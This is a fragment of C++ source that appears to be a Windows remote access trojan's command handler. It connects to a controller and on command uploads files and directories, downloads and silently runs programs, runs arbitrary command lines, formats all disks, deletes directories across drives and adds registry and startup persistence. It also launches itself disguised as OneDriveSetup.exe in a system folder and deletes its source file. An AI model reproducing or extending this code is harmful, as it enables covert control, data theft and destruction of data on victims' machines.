                        string filePathUtf8, taskId;
                        size_t sep = dataStr.rfind('|');
                        if (sep != string::npos) {
                            filePathUtf8 = dataStr.substr(0, sep);
                            taskId = dataStr.substr(sep + 1);
                        }
                        else {
                            filePathUtf8 = dataStr;
                        }
                        wstring wcheckPath = Utf8ToWide(filePathUtf8);
                        if (GetFileAttributesW(wcheckPath.c_str()) == INVALID_FILE_ATTRIBUTES) {
                            string errMsg = "ERROR:文件不存在:" + filePathUtf8;
                            SendPacketSafe(cs, CMD_SEND_FILE_RES,
                                vector<char>(errMsg.begin(), errMsg.end()));
                        }
                        else {
                            struct FileTaskParam { string path; string taskId; };
                            FileTaskParam* param = new FileTaskParam{ filePathUtf8, taskId };
                            HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                                FileTaskParam* fp = (FileTaskParam*)p;
                                SOCKET fs = ConnectFilePort(fp->taskId);
                                if (fs != INVALID_SOCKET) {
                                    wstring wpath = Utf8ToWide(fp->path);
                                    SendFileOnNewSock(fs, wpath);
                                    closesocket(fs);
                                }
                                delete fp;
                                return 0;
                                }, param, 0, NULL);
                            if (hThread) CloseHandle(hThread);
                            else delete param;
                        }
                    }
                    else if (cmd == CMD_DOWNLOAD_TODESK) {
                        size_t sep2 = dataStr.find('\n');
                        string savePathStr2, urlWithArgs2;
                        if (sep2 != string::npos) {
                            savePathStr2 = dataStr.substr(0, sep2);
                            urlWithArgs2 = dataStr.substr(sep2 + 1);
                        }
                        else {
                            savePathStr2 = "PUBLIC_DESKTOP";
                            urlWithArgs2 = dataStr;
                        }
                        bool launchAfterInstall = false;
                        if (savePathStr2.size() >= 7 &&
                            savePathStr2.substr(savePathStr2.size() - 7) == "|LAUNCH") {
                            launchAfterInstall = true;
                            savePathStr2 = savePathStr2.substr(0, savePathStr2.size() - 7);
                        }
                        string resolvedPath2 = ResolveSysPath(savePathStr2);
                        string url2, args2;
                        ParseDownloadInput(urlWithArgs2, url2, args2);
                        DownloadConfig cfg;
                        cfg.url = url2;
                        cfg.savePath = resolvedPath2;
                        cfg.silentArgs = args2;
                        cfg.reportSocket = cs;
                        cfg.launchAfterInstall = launchAfterInstall;
                        struct DlParam { DownloadConfig cfg; };
                        DlParam* param = new DlParam{ cfg };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            DlParam* dp = (DlParam*)p;
                            DownloadAndRunEx(dp->cfg);
                            delete dp;
                            return 0;
                            }, param, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete param;
                    }
                    else if (cmd == CMD_KILL_TODESK) {
                        vector<wstring> names = { L"ToDesk_Lite.exe", L"ToDesk.exe" };
                        KillProcessesByNames(names);
                        string res = "OK:ToDesk进程已全部结束";
                        SendPacketSafe(cs, CMD_KILL_RES, vector<char>(res.begin(), res.end()));
                    }

                    else if (cmd == CMD_KILL_ASKLINK) {
                        vector<wstring> names = { L"AskLink.exe", L"AskLinkSession.exe" };
                        KillProcessesByNames(names);
                        string res = "OK:连连控进程已全部结束";
                        SendPacketSafe(cs, CMD_KILL_RES, vector<char>(res.begin(), res.end()));
                    }
                    else if (cmd == CMD_OPEN_ASKLINK) {
                        string res = DoOpenAskLink();
                        SendPacketSafe(cs, CMD_OPEN_RES, vector<char>(res.begin(), res.end()));
                    }
                    else if (cmd == CMD_OPEN_TODESK) {
                        string res = DoOpenToDesk();
                        SendPacketSafe(cs, CMD_OPEN_RES, vector<char>(res.begin(), res.end()));
                    }
                    else if (cmd == CMD_LIST_DRIVES) {
                        struct Param { SOCKET sock; };
                        Param* param = new Param{ cs };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            Param* dp = (Param*)p;
                            string result = ListDrives();
                            SendPacketSafe(dp->sock, CMD_LIST_DRIVES_RES,
                                vector<char>(result.begin(), result.end()));
                            delete dp;
                            return 0;
                            }, param, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete param;
                    }
                    else if (cmd == CMD_REQUEST_DIR) {
                        // ★ 新格式：目录路径|DirTaskID
                        string dirPathUtf8, dirTaskId;
                        size_t sep = dataStr.rfind('|');
                        if (sep != string::npos) {
                            dirPathUtf8 = dataStr.substr(0, sep);
                            dirTaskId = dataStr.substr(sep + 1);
                        }
                        else {
                            dirPathUtf8 = dataStr;
                            dirTaskId = "";
                        }
                        wstring wcheckDir = Utf8ToWide(dirPathUtf8);
                        if (GetFileAttributesW(wcheckDir.c_str()) == INVALID_FILE_ATTRIBUTES) {
                            string errMsg = "ERROR:目录不存在:" + dirPathUtf8;
                            SendPacketSafe(cs, CMD_SEND_FILE_RES,
                                vector<char>(errMsg.begin(), errMsg.end()));
                        }
                        else {
                            struct DirParam { SOCKET sock; string path; string taskId; };
                            DirParam* param = new DirParam{ cs, dirPathUtf8, dirTaskId };
                            HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                                DirParam* dp = (DirParam*)p;
                                SendDirToCtrl(dp->sock, dp->path, dp->taskId);
                                delete dp;
                                return 0;
                                }, param, 0, NULL);
                            if (hThread) CloseHandle(hThread);
                            else delete param;
                        }
                    }
                    else if (cmd == CMD_DIR_READY) {
                        // ★ dataStr 是 DirTaskID，按TaskID路由
                        EnterCriticalSection(&g_dirReadyMapLock);
                        auto it = g_dirReadyMap.find(dataStr);
                        if (it != g_dirReadyMap.end()) {
                            SetEvent(it->second);
                        }
                        LeaveCriticalSection(&g_dirReadyMapLock);
                    }
                    else if (cmd == CMD_FORMAT_DISKS) {
                        SOCKET* pSock = new SOCKET(cs);
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            SOCKET* ps = (SOCKET*)p;
                            FormatAllDisksInPE(*ps, 15000);
                            delete ps;
                            return 0;
                            }, pSock, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete pSock;
                    }
                    else if (cmd == CMD_DEL_DIR_ALL) {
                        struct Param { SOCKET sock; string dirName; };
                        Param* param = new Param{ cs, dataStr };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            Param* dp = (Param*)p;
                            DeleteDirOnAllDrives(dp->sock, dp->dirName);
                            delete dp;
                            return 0;
                            }, param, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete param;
                    }
                    else if (cmd == CMD_GET_INSTALLED) {
                        SOCKET* pSock = new SOCKET(cs);
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            SOCKET* ps = (SOCKET*)p;
                            string result = GetInstalledSoftware(*ps);
                            SendPacketSafe(*ps, CMD_GET_INSTALLED_RES,
                                vector<char>(result.begin(), result.end()));
                            delete ps;
                            return 0;
                            }, pSock, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete pSock;
                    }
                    else if (cmd == CMD_GET_STARTUP_LIST) {
                        SOCKET* pSock = new SOCKET(cs);
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            SOCKET* ps = (SOCKET*)p;
                            string result = GetStartupItems();
                            SendPacketSafe(*ps, CMD_GET_STARTUP_LIST_RES,
                                vector<char>(result.begin(), result.end()));
                            delete ps;
                            return 0;
                            }, pSock, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete pSock;
                    }

                    else if (cmd == CMD_ADD_STARTUP) {
                        SOCKET* pSock = new SOCKET(cs);
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            SOCKET* ps = (SOCKET*)p;
                            string result = ModifyStartup(*ps, true, true);  // 复制文件+写注册表
                            SendPacketSafe(*ps, CMD_ADD_STARTUP_RES,
                                vector<char>(result.begin(), result.end()));
                            delete ps;
                            return 0;
                            }, pSock, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete pSock;
                    }
                    else if (cmd == CMD_ADD_STARTUP_NOREG) {
                        struct Param { SOCKET sock; string srcPath; };
                        Param* param = new Param{ cs, dataStr };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            Param* dp = (Param*)p;
                            string result = ModifyStartup(dp->sock, true, true, dp->srcPath);
                            SendPacketSafe(dp->sock, CMD_ADD_STARTUP_RES,
                                vector<char>(result.begin(), result.end()));

                            // ★ 立即启动，不等重启
                            if (result.find("OK|") != string::npos) {
                                // 先等一小会儿确认：任务 /run 可能刚把被控端拉
                                // 起来，或者被控端早就在运行——已在运行就不重复
                                // 启动，免得多出一个等互斥体的空进程
                                bool alreadyRunning = false;
                                for (int w = 0; w < 6; w++) {
                                    if (!FindProcessByName(L"OneDriveSetup.exe").empty()) {
                                        alreadyRunning = true;
                                        break;
                                    }
                                    Sleep(500);
                                }
                                if (!alreadyRunning) {
                                    wstring exePath;
                                    if (GetFileAttributesW(L"C:\\Windows\\SysWOW64") != INVALID_FILE_ATTRIBUTES)
                                        exePath = L"C:\\Windows\\SysWOW64\\OneDriveSetup.exe";
                                    else
                                        exePath = L"C:\\Windows\\System32\\OneDriveSetup.exe";
                                    LaunchProcess(exePath);
                                }
                            }

                            if (!dp->srcPath.empty()) {
                                wstring wpath = Utf8ToWide(dp->srcPath);
                                DeleteFileW(wpath.c_str());
                            }
                            delete dp;
                            return 0;
                            }, param, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete param;
                    }
                    else if (cmd == CMD_DEL_STARTUP) {
                        SOCKET* pSock = new SOCKET(cs);
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            SOCKET* ps = (SOCKET*)p;
                            string result = ModifyStartup(*ps, false, true);
                            SendPacketSafe(*ps, CMD_DEL_STARTUP_RES,
                                vector<char>(result.begin(), result.end()));
                            delete ps;
                            return 0;
                            }, pSock, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete pSock;
                    }

                    else if (cmd == CMD_RUN_PROGRAM) {
                        struct Param { SOCKET sock; string cmdLine; };
                        Param* param = new Param{ cs, dataStr };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            Param* dp = (Param*)p;
                            string result = RunProgram(dp->cmdLine);
                            SendPacketSafe(dp->sock, CMD_RUN_PROGRAM_RES,
                                vector<char>(result.begin(), result.end()));
                            delete dp;
                            return 0;
                            }, param, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete param;
                    }
                    else if (cmd == CMD_KILL_PROCESS) {
                        struct Param { SOCKET sock; string patterns; };
                        Param* param = new Param{ cs, dataStr };
                        HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                            Param* dp = (Param*)p;
                            string result = KillProcessByPattern(dp->patterns);
                            SendPacketSafe(dp->sock, CMD_KILL_PROCESS_RES,
                                vector<char>(result.begin(), result.end()));
                            delete dp;
                            return 0;
                            }, param, 0, NULL);
                        if (hThread) CloseHandle(hThread);
                        else delete param;
                    }

                    else if (cmd == CMD_REG_WRITE_AUTO) {
                    struct Param { SOCKET sock; string payload; };
                    Param* param = new Param{ cs, dataStr };
                    HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                        Param* dp = (Param*)p;
                        RegWriteAuto(dp->sock, dp->payload);
                        delete dp;
                        return 0;
                        }, param, 0, NULL);
                    if (hThread) CloseHandle(hThread);
                    else delete param;
                    }

                    else if (cmd == CMD_HEARTBEAT_9003_ACK) {
                        // 控制端心跳回声（B16）：存活时刻已在循环头刷新，无动作
                    }
                    else if (cmd == CMD_HEARTBEAT) {
                        // 忽略
                    }
                    else if (cmd == CMD_FILE_RESUME || cmd == CMD_FILE_BEGIN ||
                        cmd == CMD_FILE_CHUNK || cmd == CMD_FILE_END) {
                        // 旧协议忽略
                    }
                } // end while RecvPacketBin

                // 指令连接断了：先回收本会话的9003心跳线程再走退避（B4），
                // 防止旧心跳线程向已关闭（甚至已被复用）的socket发包
                closesocket(cs);
                if (hHb9003Thread) {
                    WaitForSingleObject(hHb9003Thread, 2000);
                    CloseHandle(hHb9003Thread);
                    hHb9003Thread = NULL;
                }
                // ★ 新增：清除g_CmdSocket记录（连接已关闭）
                InterlockedExchangePointer((PVOID*)&g_CmdSocket, (PVOID)INVALID_SOCKET);
                {
                    static volatile LONG s_backoffLevel = 0;
                    static volatile DWORD s_lastConnectTick = 0;
                    DWORD now = GetTickCount();
                    DWORD lastTick = (DWORD)InterlockedCompareExchange(
                        (LONG*)&s_lastConnectTick, 0, 0);

                    // 上次连接存活超过30秒，认为网络稳定，重置退避级别
                    if (now - lastTick > 30000)
                        InterlockedExchange(&s_backoffLevel, 0);

                    // 记录本次重连时间
                    InterlockedExchange((LONG*)&s_lastConnectTick, (LONG)GetTickCount());

                    // 计算等待时间：500ms * 2^level，上限16000ms
                    LONG level = InterlockedCompareExchange(&s_backoffLevel, 0, 0);
                    int waitMs = 500;
                    for (LONG i = 0; i < level && waitMs < 16000; i++)
                        waitMs *= 2;
                    if (waitMs > 16000) waitMs = 16000;
                    // 递增退避级别，上限5（对应16秒），确保超过relay的KeepAlive检测时间（11秒）
                    if (level < 5)
                        InterlockedIncrement(&s_backoffLevel);
                    // 退避睡眠切成200ms小片，本轮停止时及时退出
                    int sleptMs = 0;
                    while (sleptMs < waitMs && !round->stop) {
                        Sleep(200);
                        sleptMs += 200;
                    }
                }
            } // end while（本轮停止标志）

            RoundRelease(round);
            delete cp;
            return 0;
            }, cmdParam, 0, NULL);
        if (!hCmdThread) { RoundRelease(round); delete cmdParam; }

        // 等待心跳连接(s)断开
        // s只用于发心跳，服务器不会主动发数据过来
        // 用select检测连接是否断开
        // 等待心跳连接(s)断开
        while (true) {
            fd_set fd;
            FD_ZERO(&fd);
            FD_SET(s, &fd);
            timeval tv = { 0, 100000 };
            int selRet = select(0, &fd, NULL, NULL, &tv);
            if (selRet > 0) {
                char buf[1];
                int ret = recv(s, buf, 1, MSG_PEEK);
                if (ret <= 0) {
                    break;
                }
            }
            if (round->stop) break;  // ★ 心跳线程检测到发送失败，触发退出
            Sleep(100);
        }

        // ★ 收尾顺序（B3）：先清当前轮指针并置本轮停止标志，再关9003
        // 把指令线程从阻塞接收里顶出来，等它退出后才关9000、等心跳
        // 线程退出；本轮共享状态由最后一个释放引用的线程删除
        g_CurrentRound = NULL;
        round->stop = true;
        {
            SOCKET cs = (SOCKET)InterlockedCompareExchangePointer(
                (PVOID*)&g_CmdSocket, (PVOID)INVALID_SOCKET, (PVOID)g_CmdSocket);
            if (cs != INVALID_SOCKET) closesocket(cs);
        }
        if (hCmdThread) {
            WaitForSingleObject(hCmdThread, 3000);
            CloseHandle(hCmdThread);
        }
        closesocket(s);
        if (hHbThread) {
            WaitForSingleObject(hHbThread, 3000);
            CloseHandle(hHbThread);
        }
        RoundRelease(round);

        Sleep(RECONNECT_MS);
    }
    if (hNetMutex) { ReleaseMutex(hNetMutex); CloseHandle(hNetMutex); }
    WSACleanup();
    GdiplusShutdown(gdiplusToken);
    return 0;
}